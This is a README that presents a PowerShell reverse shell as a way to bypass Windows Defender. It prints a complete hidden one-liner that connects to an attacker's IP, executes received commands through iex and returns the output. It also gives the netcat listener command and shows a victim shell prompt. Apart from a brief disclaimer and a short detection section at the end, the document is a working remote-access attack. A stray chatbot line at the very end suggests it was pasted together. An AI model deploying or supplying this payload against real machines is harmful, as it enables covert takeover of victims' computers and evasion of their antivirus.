# ⚡ PowerShell Reverse Shell Generator (Windows Defender Bypass)

> **Disclaimer:** This project is for **educational and authorized penetration testing purposes only**. Unauthorized use of this code is illegal. The author is **not responsible** for any misuse.

---

## 🎯 Overview

This project demonstrates how to create and use a **PowerShell-based reverse shell** that can often **bypass Windows Defender** and other antivirus solutions by running entirely in memory without writing files to disk.

The reverse shell is generated using the [PowerShell For Hackers Reverse Shell Generator](https://powershellforhackers.com/tools/revshell/) and connects back to an attacker's **Netcat listener**.

---

## 🚀 Features

- ✅ **Bypasses Windows Defender** in many cases (fileless execution)
- ✅ **Pure PowerShell** (no external binaries required)
- ✅ Works on **Windows 7 → Windows 11**
- ✅ Customizable IP and port
- ✅ Compatible with `nc` / `ncat` listeners

---

## 🛠️ How It Works

1. **Attacker** hosts a Netcat listener.
2. **Victim** runs the generated PowerShell command.
3. The victim's machine initiates a reverse TCP connection.
4. Attacker gains an **interactive PowerShell session** on the target.

---

## 📦 Requirements

- **Attacker Machine**
  - Netcat (Linux, macOS, or Windows version)
  - Public or local IP address
- **Victim Machine**
  - Windows with PowerShell enabled
  - Outbound network access

---

## 🔧 Setup & Usage

### 1️⃣ Generate the Reverse Shell Command
Go to:
[https://powershellforhackers.com/tools/revshell/](https://powershellforhackers.com/tools/revshell/)

<img width="849" height="790" alt="Screenshot 2025-08-01 212813" src="https://github.com/user-attachments/assets/6759871b-4aa4-4050-bee5-17e5837b55ae" />

Enter:
- **IP Address** → Your attacker machine IP
- **Port** → Listening port (e.g., 4444)

Example generated command:
```powershell
powershell -nop -w hidden -c "$client = New-Object System.Net.Sockets.TCPClient('192.168.1.100',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}"
```

<img width="862" height="466" alt="Screenshot 2025-08-01 212906" src="https://github.com/user-attachments/assets/4046ede8-f7fd-49d9-b550-1d354708af59" />

---

### 2️⃣ Start a Netcat Listener

On the attacker machine:

```bash
nc -lvnp 4444
```

---

### 3️⃣ Execute on Victim Machine

Run the generated PowerShell command on the victim system.

If successful, you’ll see:

```
PS C:\Users\victim\Documents>
```
<img width="591" height="598" alt="Screenshot 2025-08-01 212922" src="https://github.com/user-attachments/assets/78964789-b6df-4b63-a19f-ba2ad501ff2d" />

You can now run commands interactively.

---

## ⚠️ Security Notes

* This technique **often bypasses Windows Defender** because it:

  * Runs entirely in memory
  * Uses native PowerShell and TCP sockets
  * Avoids writing payload files to disk
* Still, modern EDR solutions can detect suspicious PowerShell activity.
* Use in **isolated lab environments only**.

---

## 🛡️ Detection & Defense

* Monitor for hidden PowerShell processes: `powershell.exe -w hidden`
* Detect outbound traffic to suspicious IPs
* Enable Microsoft Defender Attack Surface Reduction (ASR) rules
* Use an EDR that inspects command-line behavior
Do you want me to include that in the README?
```
